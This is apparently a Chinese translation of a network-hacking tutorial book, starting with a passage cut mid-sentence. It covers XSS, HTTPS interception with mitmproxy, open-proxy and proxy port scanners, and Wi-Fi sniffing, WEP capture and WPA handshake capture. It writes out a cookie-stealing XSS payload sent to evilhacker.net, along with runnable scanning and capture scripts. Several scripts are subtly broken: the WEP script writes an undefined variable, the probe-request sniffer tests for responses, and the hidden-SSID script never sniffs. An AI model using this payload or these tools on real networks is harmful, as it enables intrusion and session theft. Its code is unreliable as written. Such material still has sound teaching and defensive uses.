如今，命令注入大多只能在嵌入式设备中找到，如交换机、打印机、家庭路由器或监控摄像头。这是因为它们经常直接在操作系统级别执行命令，以向用户显示数据或激活系统配置更改。这使得命令注入攻击仍然具有吸引力，尤其是因为系统管理员不像更新普通系统那样频繁地更新嵌入式设备。他们似乎认为它们只是硬件，而忽略了它们运行可通过网络访问的代码这一事实。此外，大多数管理员不会相信其入侵检测日志，如果日志报告打印机或监控

### 7.11 跨站脚本攻击

跨站脚本攻击，简称 XSS，是一种通过可攻击的 Web 服务器将代码（主要是 Javascript）传输到客户端的攻击方式，例如窃取会话 cookie。如果 Web 应用程序允许用户插入 HTML 或脚本代码而未进行适当过滤，并且未转义地输出这些代码，就可能发生 XSS 攻击。例如，搜索框就可能出现这种情况。攻击者可以搜索语句 `<script>alert(document.cookies);</script>`，如果应用程序存在漏洞，就会弹出一个对话框。通过将结果设置为不显示在弹出窗口中，而是重定向到他们控制的服务器，他们就可以窃取 cookie。`<script>location.href='http://evilhacker.net/save_input.cgi?cookies' + document.cookies;</script>`。假设搜索查询的输入是通过 GET 请求执行的，因此参数直接通过 URL 指定。那么攻击者可以将这样一个精心构造的 URL 发送给受害者，并等待他们点击它。这被称为非持久性 XSS。除此之外，当然还有持久性变体。区别在于攻击代码被保存在某处，例如博客或论坛的评论功能中。

不仅包围 HTML 标签的尖括号是危险字符，像百分号这样的字符也是危险的，因为它允许形成 URL 编码的字符。例如，%3C 和 %3E 分别代表 < 和 >。

多年来，人们开发了越来越多巧妙的技术来利用 XSS 漏洞，如今通过 XSS 构建僵尸网络（例如使用 BeeF 框架）或通过注入 Javascript 代码来扫描内网端口已成为标准做法。这甚至可能导致其他系统被入侵，例如成功扫描家庭路由器，尝试使用默认密码登录，并借助端口转发配置后门，允许互联网上的任何人直接访问你的内部计算机。

XSS 并不像看起来那样无害，也绝不是一个可以忽视的安全漏洞，但许多 IT 人员仍然这样认为。

如果你不禁用 TRACE 方法，你的 Web 服务器也可能被用于 XSS 攻击。

作者不再打印另一个代码示例，因为它与之前的示例除了 `inject_chars` 中的列表外完全相同。

完全禁用 Javascript 已不再是防止 XSS 攻击的真正选择，因为太多网站依赖 Javascript 和 AJAX，没有它们将无法使用。因此，你应该安装一个允许选择性启用 Javascript 代码的浏览器插件。Firefox 最常见的解决方案是 NoScript 插件，你可以在这里找到：[http://noscript.net/](http://noscript.net/)。Chrome 浏览器直接内置了这样的过滤器，但遗憾的是没有仅临时允许的选项。

### 7.12 SSL 嗅探

整个 Web 安全以及 SMTP、IMAP、POP3、IRC、Jabber、ICQ 甚至完整 VPN 等服务在加密和认证方面的安全性，都基于安全套接字层协议，简称 SSL。

SSL 本身基于 x509 证书、证书颁发机构（CA），它们构建了一个公钥基础设施（PKI），并使用公钥算法来加密和签名数据。这听起来相当复杂，并且大量包含了诸如权威、加密和证书之类的漂亮词汇，所以它一定很棒且安全，对吧？;)

但 SSL 在底层到底是如何运作的呢？一个 CA，即某个公司或国家，生成一个公钥密钥对。密钥对的公钥部分会分发给每个人，因为它用于验证证书的真实性。私钥用于签署证书。证书不过是公钥与一些元数据（如通用名称（例如主机或域名）和一些地址数据）的组合。

一个希望使用 SSL 保护其服务的网站会生成一个新的公钥对。公钥与名称和地址等元数据一起被打包成证书签名请求（CSR）。稍后我们将详细查看这一点。CSR 被发送给证书颁发机构，CA 使用其自己的私钥对 CSR 进行签名，从而生成一个证书。此证书保存在受保护的 Web 服务器上。

如果浏览器现在通过 HTTPS 协议连接到网页，它会发起 SSL 握手。在 `Client Hello` 消息中，客户端发送其支持的 SSL/TLS 版本以及加密/认证机制。如果服务器支持其中一种组合，它会响应一个 `Server Hello` 消息，其中包含服务器证书。可选地，服务器可以请求客户端的证书。一旦客户端使用集成在浏览器中的 CA 公钥验证了服务器证书的签名，它就会向服务器发送一个使用服务器证书中找到的公钥加密的随机数。这个随机数用于生成会话密钥，整个流量都将使用该密钥进行加密。最后，双方通过发送 `Client finished` 或 `Server finished` 消息来确认握手成功。

到目前为止一切顺利。顺便说一句，这个过程对所有 SSL 协议都是通用的，不仅限于 HTTPS，但我们提醒自己一个基本原则：简单是安全的关键。

看看你的浏览器信任的长长 CA 列表。你可能会感到头晕。SSL 安全的质量仅取决于所有这些公司和机构的安全性。然而，有些公司保护其系统的能力似乎并不像应有的那样好。例如，DigiNotar 因被滥用为 Google 和 Facebook 等流行网页签发证书而声名狼藉，这些证书后来被用于中间人攻击。几周后，KPN 的子公司 Gemnet 因忘记用密码保护其 Phpmyadmin 安装而受到负面关注。是否信任这样的公司由你决定。

攻击者甚至不一定需要有效的证书就能成功入侵 HTTPS 连接！他或她只需寄希望于用户的轻信或常见的“尽快点击确定”的反射来绕过系统的安全性。我们将编写一个小工具来演示这一点。它利用了 Aldo Cortesi 编写的 mitmproxy 模块。

Mitmproxy 与 Scapy 类似，是一个 Python 模块，你可以将其集成到你的程序中，也可以作为独立工具使用。

Mitmproxy 作为工具由两个程序组成：`mitmdump`，它自称是 HTTP 的 Tcpdump（因此它显示流经的流量），以及 `mitmproxy`，一个拦截 Web 代理，它不仅可以显示流量，还可以直接操作流量。

首先，让我们借助 libmproxy 模块编写一个基本的 HTTPS 嗅探器，但在深入源代码之前，我们先快速**使用 openssl 生成一个自签名证书**。

第一步是生成一个新的私钥。输入任意密码。这个密钥就是我们自己的 CA。

```
openssl genrsa -des3 -out server.key 1024
```

使用下一个命令，我们从密钥中移除密码，以便能够轻松地将其导入我们的程序。

```
openssl rsa -in server.key.org -out server.key
```

然后我们使用此密钥创建证书签名请求（CSR）。因此，我们必须输入一些证书元数据（或者直接按回车、回车、回车、回车...使用一些默认值）。

```
openssl req -new -key server.key -out server.csr
```

最后但同样重要的是，我们使用我们的私钥对 CSR 进行签名。这就是 CA 所做的全部工作，除了维护一个称为 CRL 的已吊销证书列表。

```
openssl x509 -req -days 365 -in server.csr \
    -signkey server.key -out server.crt
```

现在我们来处理我们的 HTTPS 嗅探源代码。

```
#!/usr/bin/python

from libmproxy import controller, proxy

class Sniffer(controller.Master):
    def run(self):
        try:
            return controller.Master.run(self)
        except KeyboardInterrupt:
            self.shutdown()

    def handle_request(self, request):
        print "Got request\n" + str(request.headers)
        request._ack()

    def handle_response(self, response):
        print "Got response\n" + str(response.headers)
        print response.content
        response._ack()
```

### 7.13 代理扫描器

开放代理对于匿名上网非常实用。根据其配置，你甚至可以通过发出CONNECT命令将多个代理串联起来。除此之外，代理还提供了连接到那些原本会被防火墙阻止的主机和端口的机会，配置错误的代理甚至可能成为你内网的一个漏洞。2002年，阿德里安·拉莫就利用这样一个安全漏洞进入了《纽约时报》的内网，相关记录可在 http://www.securityfocus.com/news/340 查阅。

有足够多的理由编写一个程序，通过尝试与已知的代理端口（如3128和8080）建立直接的套接字连接，来扫描一个IP段中的开放代理服务器。除非另有说明，程序将尝试访问Google，以确认代理是否真正开放并按预期工作。自动检测并非看起来那么简单，因为即使Web服务器拒绝访问，也可能返回HTTP 200状态码和一个自定义错误页面。因此，该工具会转储整个HTML代码，以便用户自行判断请求是否成功。

```python
#!/usr/bin/python

import sys
import os
import socket
import urllib
from random import randint

# 常用代理端口
proxy_ports = [3128, 8080, 8181, 8000, 1080, 80]

# 我们尝试获取的URL
get_host = "www.google.com"
socket.setdefaulttimeout(3)

# 从起始/停止IP获取IP列表
def get_ips(start_ip, stop_ip):
    ips = []
    tmp = []

    for i in start_ip.split('.'):
        tmp.append("%02X" % long(i))

    start_dec = long(''.join(tmp), 16)
    tmp = []

    for i in stop_ip.split('.'):
        tmp.append("%02X" % long(i))

    stop_dec = long(''.join(tmp), 16)

    while(start_dec < stop_dec + 1):
        bytes = []
        bytes.append(str(int(start_dec / 16777216)))
        rem = start_dec % 16777216
        bytes.append(str(int(rem / 65536)))
        rem = rem % 65536
        bytes.append(str(int(rem / 256)))
        rem = rem % 256
        bytes.append(str(rem))
        ips.append(".".join(bytes))
        start_dec += 1

    return ips

# 尝试连接到代理并获取一个URL
def proxy_scan(ip):
    # 遍历每个代理端口
    for port in proxy_ports:
        try:
            # 尝试连接到该端口的代理
            s = socket.socket(socket.AF_INET,
                           socket.SOCK_STREAM)
            s.connect((ip, port))
            print ip + ":" + str(port) + " OPEN"

            # 尝试获取URL
            print "GET " + get_host + " HTTP/1.0\n"
            s.send("GET " + get_host + " HTTP/1.0\r\n")
            s.send("\r\n")

            # 获取并打印响应
            while 1:
                data = s.recv(1024)

                if not data:
                    break

                print data

            s.close()
        except socket.error:
            print ip + ":" + str(port) + " Connection refused"

# 解析参数
if len(sys.argv) < 2:
    print sys.argv[0] + ": <start_ip-stop_ip>"
    sys.exit(1)
else:
    if len(sys.argv) == 3:
        get_host = sys.argv[2]

    if sys.argv[1].find('-') > 0:
        start_ip, stop_ip = sys.argv[1].split("-")
        ips = get_ips(start_ip, stop_ip)

        while len(ips) > 0:
            i = randint(0, len(ips) - 1)
            lookup_ip = str(ips[i])
            del ips[i]
            proxy_scan(lookup_ip)
    else:
        proxy_scan(sys.argv[1])
```

调用 `socket.socket(socket.AF_INET, socket.SOCK_STREAM)` 会创建一个TCP套接字，并通过对其调用 `connect()` 将其连接到给定端口的远程主机。如果此操作没有以 `socket.error` 终止，我们就连接成功了。接着，我们通过一个HTTP GET命令，礼貌地请求访问Google或任何其他给定主机的根URL，以1,024字节的块读取响应（只要有数据可接收），并将结果转储到控制台。

### 7.14 代理端口扫描器

在上一节中，我们扫描的是开放代理本身，现在我们将使用它们来对其他计算机进行端口扫描。HTTP CONNECT方法不仅允许我们指定目标主机，还允许指定一个TCP端口。尽管Web代理假设对方总是使用HTTP协议，如果情况并非如此它会抱怨，但只要我们能获得所需的信息（即端口可访问），这就不应该困扰我们。如果请求的端口返回了包含版本信息的横幅，我们将在屏幕上打印出来。

#!/usr/bin/python

import sys
from socket import socket, AF_INET, SOCK_STREAM

if len(sys.argv) < 4:
    print sys.argv[0] + ": <proxy> <port> <target>"
    sys.exit(1)

# 遍历每个感兴趣的端口
for port in (21, 22, 23, 25, 80, 443, 8080, 3128):

    # 向代理服务器打开一个TCP套接字
    sock = socket(AF_INET, SOCK_STREAM)
    sock.connect((sys.argv[1], int(sys.argv[2])))

    # 尝试连接到目标主机和指定端口
    sock.send("CONNECT " + sys.argv[3] + ":" + str(port) + " HTTP/1.1\r\n\r\n")
    resp = sock.recv(1024)

    # 从HTTP响应行中解析状态码
    try:
        status = int(resp.split(" ")[1])
    except (IndexError, ValueError):
        status = None

    # 一切正常吗？
    if status == 200:
        sock.send("GET / HTTP/1.0\r\n\r\n")
        resp = sock.recv(1024)
        print "端口 " + str(port) + " 是开放的"
        print resp

    # 收到错误
    elif status >= 400 and status < 500:
        print "代理服务器有问题！扫描被拒绝。"
        break
    elif status >= 500:
        print "端口 " + str(port) + " 是关闭的"
    else:
        print "未知错误！收到 " + resp

    sock.close()

`for` 循环遍历一组感兴趣的端口，向代理服务器打开一个套接字连接，并命令它借助CONNECT方法联系目标主机的当前端口。我们使用HTTP版本1.1，因为这是第一个实现该方法的版本。作为响应，我们期望得到类似 `HTTP/1.1 200 OK` 的内容。

响应字符串按空格分割，第二个组成部分（200）被转换为整数。如果此操作成功且状态码为200，则表示连接成功，因此目标主机上的该端口是开放的。

现在我们告诉代理服务器访问根URL `/`。这里我们使用HTTP 1.0，因为我们想避免添加额外的Host头。对方可能不理解或忽略该请求。只要我们收到响应，就会读取它，希望能捕获包含服务器软件和版本的横幅信息。

如果我们收到的状态码在400到499之间，代理服务器告知我们它不愿意处理我们的请求；而状态码502、503或504则表示远程站点由于端口关闭或防火墙过滤而没有响应。

### 7.15 工具

#### 7.15.1 SSL Strip

SSL Strip 是一个可以用来将HTTPS连接转换为HTTP连接的工具。它并没有使用什么神奇的技术来完成这项工作，它只是替换了嗅探到的流量中所有HTTPS链接的协议。攻击者必须首先发起某种中间人攻击，以确保受害者的流量流经他的主机。

源代码以及Blackhat-DC-2009会议上的讲座视频可从 http://www.thoughtcrime.org/software/sslstrip/ 下载。

#### 7.15.2 Cookie Monster

Cookie Monster (http://fscked.org/projects/cookiemonster) 会记住客户端访问过的所有HTTPS页面。之后，它等待客户端连接到任何HTTP站点，并在HTML代码中注入一个 `<img>` 标签，其src属性指向cookie路径。对于像Gmail这样的知名网站，它知道cookie路径，但对于未知的页面，它只是尝试使用DNS请求的主机名。

只要cookie没有设置secure标志，它就会被发送，Cookie Monster就可以收集它。

#### 7.15.3 Sqlmap

Sqlmap 是一个顶级的SQL注入扫描器。它不仅可以检测网页中的各种SQL注入漏洞，还提供了上传和下载文件、执行命令以及破解数据库密码的可能性。它支持多种数据库管理系统，如MySQL、Oracle、PostgreSQL、Microsoft SQL、Microsoft Access、SQLite、Firebird、Sybase和SAP MaxDB。

Sqlmap的主页可以在 http://sqlmap.sourceforge.net/ 找到。

#### 7.15.4 W3AF

W3AF (w3af.sourceforge.net) 是 Web Application Attack and Audit Framework 的缩写，可以说，它是Web应用程序的Metasploit。它提供了用于（盲）SQL注入、命令注入、本地文件包含漏洞利用、XSS、缓冲区溢出和格式化字符串漏洞利用的插件，一个用于基本和基于表单的认证机制的暴力破解器，以及一长串信息收集工具，如网络爬虫、反向/透明代理检测器、Web服务器和Web应用程序防火墙指纹识别器、后门检测、验证码识别、Google黑客扫描器、URL模糊测试器……这个列表还可以继续扩展一段时间。你当然也可以用Python编写自己的插件来增强W3AF。

## Wifi的乐趣

**摘要** 关于Wifi我还需要说什么吗？全世界都在使用它。如今，互联网服务提供商提供的路由器通常包含一个接入点。大多数普通计算机用户现在应该知道WEP是完全不安全的。
但Wifi集成到的设备远不止家庭或公司局域网。每部新手机都有Wifi支持。一些超市用于广播（例如“Lieselotte女士请到3号收银台”）的VoIP基础设施是通过Wifi路由的。公交车、火车和车站的广告牌，甚至监控摄像头，通常都使用Wifi作为传输技术。作者实际上在医院里看到过带有Wifi接口的医疗设备！
Wifi如此便宜、可独立部署且时尚，因此经常被内置到你从未预料到的地方，或者由于巨大的安全风险而你不想看到的地方。

### 8.1 协议概述

Wifi (802.11) 网络根据所使用的标准，通过无线电在2.4、3.6（仅802.11y）或5（仅802.11 a/h/j/n）GHz频率上传输。最常用的无线电频率是2.4 GHz，它被划分为11-14个信道；5 GHz则根据地区不同划分为16、34、36、38、40、42、44、46、48、52、56、60、64、100、104、108、112、116、120、124、128、132、136、140、149、153、157、161、165、183-189、192和196等信道（图8.1）。
你可以以ad-hoc模式或基础设施模式运行Wifi网络。**Ad-Hoc** 模式涉及两个或多个直接相互通信的站点。在**基础设施模式**（受控模式）下，另一个称为接入点（AP）的组件充当连接器。因此，网络被组织成星型网络，但由于无线电频率层，其行为更像集线器而非交换机。此外，Wifi网卡可以设置为主模式（接入点）、`中继器`模式或`监听`模式。**中继器**模式通过重新传输所有数据包来放大信号。处于**监听**模式的网卡就像处于混杂模式的以太网卡，接收所有经过的数据包，无论它们是否是发给它的。
通常，Wifi网络以基础设施模式运行。每隔几毫秒，接入点会发送所谓的信标帧，向外界宣告它有一个网络可供使用。**信标**包含有关网络的信息，例如**SSID**，它定义了网络的名称，但可以由任何你喜欢的字符或字节组成。大多数时候，信标还会透露支持的传输速率，以及可选的其他数据，如使用的信道和应用的安全机制。客户端了解可用Wifi网络的另一种方法是发送探测请求。通过这种方式，客户端要么明确请求它曾经连接过的网络，要么将0字节设置为SSID，这也被称为**广播SSID**。

**探测请求**通常会得到**探测响应**数据包的回复。当客户端找到一个它想建立连接的网络时，它首先发送一个**认证**数据包。这应该得到另一个认证数据包的响应。根据数据包的状态，它将认证视为成功或失败。之后，发送一个**关联请求**数据包，并得到一个**关联响应**的回复。根据应用的安全特性，可能还需要一个由四个数据包组成的额外EAP握手。WPA和WPA2就是这种情况。802.11网络的接入过程在第8.12节中有更详细的解释。

802.11知道三种不同类型的数据包，也称为帧：管理帧、数据帧和控制帧。管理帧包括所有数据包，如信标、探测请求和响应、（取消）认证和（取消）关联。数据帧包含要传输的实际有效载荷，而控制帧用于预留介质以及确认数据包的正确接收。

**帧控制头**定义了数据包的类型和子类型。**管理帧**的**类型为0**，**控制帧**的**类型为1**，**数据帧**的**类型为2**。每个管理帧子类型的含义在表8.1中解释。它们对于在Wireshark中过滤Wifi流量非常有用，例如 `wlan.fc.subtype!=8` 会丢弃所有信标数据包。

Duration头用于声明在接收到当前数据包后，介质应被阻塞多少微秒以完成整个传输。

控制帧 请求发送（**RTS**）和清除发送（**CTS**）用于预留介质。一个想要发送大量数据的站点可以首先发送一个带有集成duration头的RTS数据包。其他站点在收到后会用CTS数据包响应，从而通知它们愿意在duration时间持续期间停止发送数据包以避免冲突。该事务包括RTS/CTS数据包以及数据包及其ACK数据包。

**目标地址（addr1）** 包含最终应接收该数据包的站点的MAC地址。**源地址（addr2）** 当然是发送该数据包的站点的地址。

## 8.1 管理帧子类型

| 编号 | 名称 |
|---|---|
| 0 | 关联请求 |
| 1 | 关联响应 |
| 2 | 重关联请求 |
| 3 | 重关联响应 |
| 4 | 探测请求 |
| 5 | 探测响应 |
| 8 | 信标 |
| 9 | 流量指示消息通告 |
| 10 | 取消关联 |
| 11 | 认证 |
| 12 | 取消认证 |
| 13 | 操作 |

数据包从哪个站点发出，**接收站地址（addr3）** 就是用于传输该数据包的接入点或网桥的地址。

下一个头部是序列控制头部，由分片号和序列号组成。802.11网络中的每个数据包都会获得一个唯一的**序列号**。这个数字不像TCP那样按字节递增，而是**每发送一个数据包就增加一**。过大的数据包会被分割成更小的片段，并获得一个从零开始的唯一分片号。每个分片的分片号递增一。此外，帧控制头部中的更多分片位被设置为1。与TCP不同，序列号不用于确认数据包，而**仅用于过滤重复项**。在802.11中，数据包的发送就像打乒乓球。发送方每发送一个数据包，都会等待确认后再发送下一个。分片也是如此。未被确认的数据包会在短时间内重传，并且重试位（也是帧控制头部的一部分）加一。

这些是典型网络中最重要的组成部分。802.11还有更多的帧类型、操作模式和扩展。为了获得完整的概述，作者建议在一个漫长而寒冷的冬夜研究RFC。可以在以下URL找到：[standards.ieee.org/getieee802/download/802.11-2007.pdf](standards.ieee.org/getieee802/download/802.11-2007.pdf)。

### 8.2 所需模块

与本书中的大多数源代码一样，这些代码也使用了巧妙的Scapy库。为了主动扫描Wifi网络，我们还需要`pythonwifi`模块。两者都可以通过经典的魔法命令安装：

```
pip install pythonwifi
pip install scapy
```

需要指出的是，pythonwifi模块只能在GNU/Linux上安装，因为它使用的是内核的无线API。

### 8.3 Wifi扫描器

首先，我们编写一个工具来扫描周围环境中的Wifi网络。多亏了pythonwifi模块，只需几行Python代码即可完成。

```python
#!/usr/bin/python

from pythonwifi.iwlibs import Wireless

frequency_channel_map = {
    2412000000: "1",
    2417000000: "2",
    2422000000: "3",
    2427000000: "4",
    2432000000: "5",
    2437000000: "6",
    2442000000: "7",
    2447000000: "8",
    2452000000: "9",
    2457000000: "10",
    2462000000: "11",
    2467000000: "12",
    2472000000: "13",
    2484000000: "14",
    5180000000: "36",
    5200000000: "40",
    5220000000: "44",
    5240000000: "48",
    5260000000: "52",
    5280000000: "56",
    5300000000: "60",
    5320000000: "64",
    5500000000: "100",
    5520000000: "104",
    5540000000: "108",
    5560000000: "112",
    5580000000: "116",
    5600000000: "120",
    5620000000: "124",
    5640000000: "128",
    5660000000: "132",
    5680000000: "136",
    5700000000: "140",
    5735000000: "147",
    5755000000: "151",
    5775000000: "155",
    5795000000: "159",
    5815000000: "163",
    5835000000: "167",
    5785000000: "171"
}

wifi = Wireless("wlan0")

for ap in wifi.scan():
    print "SSID: " + ap.essid
    print "AP: " + ap.bssid
    print "Signal: " + str(ap.quality.getSignallevel())
    print "Frequency: " + str(ap.frequency.getFrequency())
    print "Channel: " + frequency_channel_map.get(ap.frequency.getFrequency())
    print ""
```

`scan()`函数，顾名思义，扫描在构造函数`Wireless()`中定义的网络接口上的接入点，并返回一个接入点（`Iwscanresult`）对象列表。对于每个接入点，我们打印其SSID（网络名称）、BSSID（其硬件地址）、信号强度、频率和信道。信道是从频率推导出来的。在2.412 GHz频率上广播的Wifi卡，其数据在信道1上发送；使用2.442 GHz的则在信道7上发送。

扫描是一种主动操作。该工具会发送带有设定广播SSID的探测请求数据包。这就是为什么像Netstumbler（Windows上最常用的扫描器）这样的扫描器如此容易被检测到。

### 8.4 Wifi嗅探器

与Wifi扫描器不同，Wifi嗅探器被动地读取网络流量，并且在最佳情况下，除了信标帧外，还会评估数据帧，以提取诸如SSID、信道和客户端IP/MAC等信息。

```python
#!/usr/bin/python

import os
from scapy.all import *

iface = "wlan0"

os.system("/usr/sbin/iwconfig " + iface + " mode monitor")

# 转储非信标、探测请求/响应的数据包
def dump_packet(pkt):
    if not pkt.haslayer(Dot11Beacon) and \
        not pkt.haslayer(Dot11ProbeReq) and \
        not pkt.haslayer(Dot11ProbeResp):
        print pkt.summary()

        if pkt.haslayer(Raw):
            print hexdump(pkt.load)
        print "\n"


while True:
    for channel in range(1, 14):
        os.system("/usr/sbin/iwconfig " + iface + \
                  " channel " + str(channel))
        print "Sniffing on channel " + str(channel)

        sniff(iface=iface,
              prn=dump_packet,
              count=10,
              timeout=3,
              store=0)
```

Wifi卡必须设置为监控模式才能读取所有数据包。这通过执行命令`iwconfig wlan0 mode monitor`来完成。

之后，我们循环遍历所有可用的14个信道，将Wifi卡设置到相应的频率，监听并捕获最多3秒的流量。如果在超时前收到了10个数据包，我们就跳到下一个信道。这种技术称为信道跳频。

对于每个嗅探到的数据包，都会调用`dump_packet()`函数。如果该数据包既不是信标、探测请求也不是探测响应，我们就打印源地址和目的地址以及使用的协议层，如果它携带任何数据，还会以十六进制和ASCII形式打印其负载。

### 8.5 探测请求嗅探器

现代计算机和智能手机操作系统会记住它们曾经连接过的所有Wifi网络，并持续询问周围环境这些网络当前是否可用。攻击者利用这些信息不仅可以从SSID推断出所有者去过哪里，还可以获取WEP密钥。这是因为某些操作系统足够“智能”，会自动尝试连接这些网络，如果只收到探测响应，就会泄露WEP密钥。在第8.14节，我们将编写一个程序，为每个探测请求模拟一个接入点。在测试案例中，作者有一台Windows机器，它会探测多年前就未连接过的网络！为了了解你的主机仍在请求哪些网络，我们将首先编写一个小型嗅探器，仅转储探测请求数据包的SSID。

```python
#!/usr/bin/python

from datetime import datetime
from scapy.all import *

iface = "wlan0"

# 打印探测请求的ssid和源地址
def handle_packet(packet):
    if packet.haslayer(Dot11ProbeResp):
        print str(datetime.now()) + " " + packet[Dot11].addr2 + \
        " searches for " + packet.info

# 将设备设置为监控模式
os.system("iwconfig " + iface + " mode monitor")

# 开始嗅探
print "Sniffing on interface " + iface
sniff(iface=iface, prn=handle_packet)
```

这段代码与Wifi扫描器示例非常相似，不同之处在于它检查捕获的数据包是否为探测请求数据包。如果是，则打印其SSID和源地址。通常SSID包含在Elt扩展头部中，但对于探测请求和探测响应数据包，它包含在info头部中。

如何删除Wifi缓存取决于操作系统甚至你使用的版本。互联网上可以找到许多教程，例如[www.stevens.edu/itwiki/w/index.php/Removing_Cached_802.1x_Credentials](http://www.stevens.edu/itwiki/w/index.php/Removing_Cached_802.1x_Credentials)。

### 8.6 隐藏SSID

一些管理员认为他们的网络不会被战争驾驶者发现，因为他们启用了“隐藏SSID”功能。这也被称为“隐藏网络”。实际上，这完全是错误的。隐藏SSID功能只是避免将SSID添加到信标帧中。这样的网络并非不可见，只是SSID未知。除了信标帧，SSID也包含在探测请求、探测响应和关联请求数据包中。感兴趣的攻击者只需等待一个客户端，也许通过发送伪造的取消认证（见第8.13节）来断开它。客户端会立即重新连接，因此至少会使用一个所需的数据包。以下脚本读取所有数据包并转储它能找到的SSID。

```python
#!/usr/bin/python

from scapy.all import *

iface = "wlan0"

# 打印探测请求、探测响应或关联请求的ssid
def handle_packet(packet):
    if packet.haslayer(Dot11ProbeReq) or \
        packet.haslayer(Dot11ProbeResp) or \
        packet.haslayer(Dot11AssoReq):
        print "Found SSID " + packet.info
```

### 8.7 MAC地址过滤

另一种保护Wi-Fi网络和公共热点的著名方法是MAC地址过滤。这意味着管理员或支付网关必须先解锁客户端的MAC地址，该客户端才能使用网络。具有其他MAC地址的数据包会被自动丢弃。只要没有人滥用，这确实能保护你的网络，但MAC地址很容易被伪造，如第2.4节所述。攻击者只需等待客户端连接，获取其MAC地址，然后将其设置为自己的地址。

```
ifconfig wlan0 hw ether c0:de:de:ad:be:ef
```

### 8.8 WEP

WEP（有线等效保密）与其名称所暗示的安全程度相去甚远。早在2002年，其加密算法就已被完全破解，并且在过去的5年多里，破解它只需几秒钟。平均而言，在建筑物外信号强度不佳的情况下执行一次攻击大约需要10分钟。**请勿使用它。**

阅读关于WEP安全性的资料时，总会遇到IV（初始化向量）和弱IV。WEP用于加密帧的密钥长度为64位或128位。实际上，使用的密钥只有40位或104位，因为前24位是所谓的**初始化向量**（IV），它确保每个数据包加密时使用的密钥不完全相同。不幸的是，WEP没有规定初始化向量应如何生成，因此有些算法会按顺序递增它们。WEP标准也没有定义密钥应多久更换一次，因此有些网络协议栈使用单个密钥加密每个帧，而有些则在一段时间后更换密钥。**弱IV**是会泄露一个或多个明文比特的初始化向量。WEP内部使用的**RC4**算法采用异或加密。

在异或组合中，只要两个组合比特中有一个为1，结果就是1，否则为0。在最极端的情况下，使用IV为0，前24位根本不会被加密，因为与0进行异或组合总是返回与之组合的比特（见图8.2）。

WEP支持多个密钥，但一次只使用一个密钥。因此，每个节点必须知道当前使用的是哪个密钥。这就是为什么每个数据包中都会发送Keyid选项。最后但同样重要的是，WEP的完整性校验算法并非密码学安全的哈希，而只是一个CRC校验和（ICV），它用RC4加密，如果密钥已知，则无法提供任何保护。

只要WEP在运行，帧控制头中的受保护帧位（通常也称为**WEP位**）就会被设置为1。

以下程序收集40,000个WEP数据包并将其保存到PCAP文件中。该文件将被输入到程序Aircrack-NG（参见第8.11节）中以破解WEP密钥。此外，该脚本会打印它捕获的每个数据包的IV、Keyid和ICV。

```python
#!/usr/bin/python

import sys
from scapy.all import *

iface = "wlan0"
nr_of_wep_packets = 40000
packets = []

# This function will be called for every sniffed packet
def handle_packet(packet):

    # Got WEP packet?
    if packet.haslayer(Dot11WEP):
        packets.append(packet)

        print "Paket " + str(len(packets)) + ": " + \
                packet[Dot11].addr2 + " IV: " + str(packet.iv) + \
                " Keyid: " + str(packet.keyid) + \
                " ICV: " + str(packet.icv)

        # Got enough packets to crack wep key?
        # Save them to pcap file and exit
        if len(packets) == nr_of_wep_packets:
            wrpcap("wpa_handshake.pcap", wpa_handshake)
            sys.exit(0)

# Set device into monitor mode
os.system("iwconfig " + iface + " mode monitor")

# Start sniffing
print "Sniffing on interface " + iface
sniff(iface=iface, prn=handle_packet)
```

### 8.9 WPA

WPA于2003年中期发布，作为临时解决方案，因为802.11联盟认识到WEP已无法再保护Wi-Fi网络。然而，新标准802.11i还远未完成。WPA的一个要求是不仅要避免WEP最大的弱点，还要能够作为纯固件更新来实现。因此，很明显RC4仍将用作流密码，因为旧Wi-Fi卡中的CPU没有足够的能力来运行更强的加密算法。

WPA利用**TKIP**协议（临时密钥完整性协议）来规避WEP最大的弱点。TKIP通过将发送方地址混入其中，将IV从24位扩展到48位。此外，它强制为每个帧使用新密钥。此外，TKIP实现了加密的MIC（消息完整性校验）而不是CRC校验和，因此即使密钥已知，数据包也无法被悄无声息地篡改。MIC还保护源地址不被伪造。另一个安全机制是TKIP头的序列号，它为每个帧递增。这应该可以避免重放攻击。

最后，WPA还扩展了登录过程。成功关联后，需要通过**EAP**（可扩展认证协议）或**EAPOL**协议（局域网上的EAP）进行认证，即著名的WPA握手。EAP是在90年代中期开发的，旨在实现一个模块化的认证框架，并应用于例如PPP。

得益于EAPOL，WPA提供了两种不同的认证方式：预共享密钥（**PSK**），即简单地输入密码，以及企业模式，它可以使用EAP支持的任何认证模块，如RADIUS、MSCHAP或通用令牌卡。我们将重点关注WPA-PSK，因为它是最常见的方法。

**WPA握手**由四个数据包组成。首先，双方使用预共享密钥（PSK，通常作为密码输入）以及SSID生成成对主密钥（PMK）。

首先，接入点生成一个256位的随机数，即所谓的**Nonce**，并将其发送给请求站点。客户端自己创建一个Nonce，并根据成对主密钥、两个Nonce值以及客户端和AP地址计算成对临时密钥（**PTK**）。PTK用于加密和签名单播流量。它将自己的Nonce连同签名（**MIC**）发送给接入点。接入点首先检查MIC。如果它是真实的，它也会计算成对临时密钥，以及组临时密钥（**GTK**），后者用于加密广播流量。广播流量不被签名。在第三个数据包中，接入点使用成对临时密钥加密并签名组临时密钥，然后发送给客户端。最后，客户端发送一个加密并签名的ACK数据包，以确认正确接收到了组临时密钥。操作顺序如图8.3所示。

这是一个相当基础的用于嗅探WPA握手的脚本。

```python
#!/usr/bin/python

from scapy.all import *

iface = "mon0"
wpa_handshake = []

def handle_packet(packet):
    # Got EAPOL KEY packet
    if packet.haslayer(EAPOL) and packet.type == 2:
        print packet.summary()
        wpa_handshake.append(packet)

        # Got complete handshake? Dump it to pcap file
        if len(wpa_handshake) >= 4:
            wrpcap("wpa_handshake.pcap", wpa_handshake)


# Set device into monitor mode
os.system("iwconfig " + iface + " mode monitor")

# Start sniffing
print "Sniffing on interface " + iface
sniff(iface=iface, prn=handle_packet)
```

该脚本并不关注是否读取了全部四个数据包，也不关注这些数据包是否来自不同的客户端。它仅仅是为了演示如何使用 Scapy 读取 WPA 握手过程并将其保存为 PCAP 格式，以便后续可以借助 Aircrack-NG 破解预共享密钥，具体方法如第 8.11 节所示。

尽管 WPA 能够很好地隐藏其来源，但它无法完全否认其作为临时解决方案被发明的事实。因此，WPA 和 WEP 一样，容易受到 Chopchop 攻击以及 ARP 注入攻击（例如 2008 年的 Beck-Tews 攻击 (dl.aircrack-ng.org/breakingwepandwpa.pdf)）的证明，这并不令人意外。WPA 被完全破解似乎只是时间问题。

### 8.10 WPA2

